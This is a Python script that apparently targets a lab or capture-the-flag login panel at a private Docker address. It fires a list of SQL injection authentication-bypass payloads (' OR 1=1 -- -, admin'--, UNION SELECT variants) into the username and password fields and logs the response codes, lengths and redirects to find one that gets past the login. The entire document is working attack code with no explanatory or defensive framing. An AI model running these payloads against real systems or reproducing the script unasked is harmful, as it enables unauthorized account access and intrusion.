import requests, sys
url="http://172.17.0.2/panel/index.php"
payloads = [
"admin", "administrator", "root", "cybershield", "test",
"admin' -- ", "admin'--", "admin'#", "admin' #", "admin' -- -",
"' OR 1=1 -- -", "' OR '1'='1' -- -", "' OR '1'='1", "' or 1=1#",
"admin' OR '1'='1' -- -", "admin' OR 1=1 -- -", "admin' OR 1=1#",
"admin') OR 1=1 -- -", "admin\") OR 1=1 -- -", "admin') OR ('1'='1' -- -",
"admin' OR 'x'='x' -- -", "admin' OR 'x'='x", "admin' OR 1=1 LIMIT 1 -- -",
"admin'/*", "admin' OR '1'='1'/*", "admin' OR 1=1;-- -",
"admin' UNION SELECT 1-- -", "admin' AND 1=1-- -", "admin' AND 1=2-- -",
"' OR 1=1 -- ", "' OR 1=1-- -", "' OR 1=1#",
"Admin' -- -", "ADMIN' -- -", "admin' -- - ",
"admin' or '1'='1' #", "admin' or '1'='1'-- -",
"admin' OR ''='", "admin' OR 1 -- -",
"admin' || '1'=='1' -- -", "admin' || 1=1 -- -",
]
for p in payloads:
    for field in ("username","password"):
        data={"username":"admin","password":"x"}
        data[field]=p
        try:
            s=requests.Session()
            r=s.post(url,data=data,allow_redirects=False,timeout=5)
            body=r.text
            marker = "error" if "Credenciales incorrectas" in body else ("OK?" if "error" not in body else "?")
            print(f"{field:8s} {p!r:40s} code={r.status_code} len={len(r.content)} loc={r.headers.get('Location')} marker={marker} prefix={body[:30]!r}")
        except Exception as e:
            print("ERR", p, e)
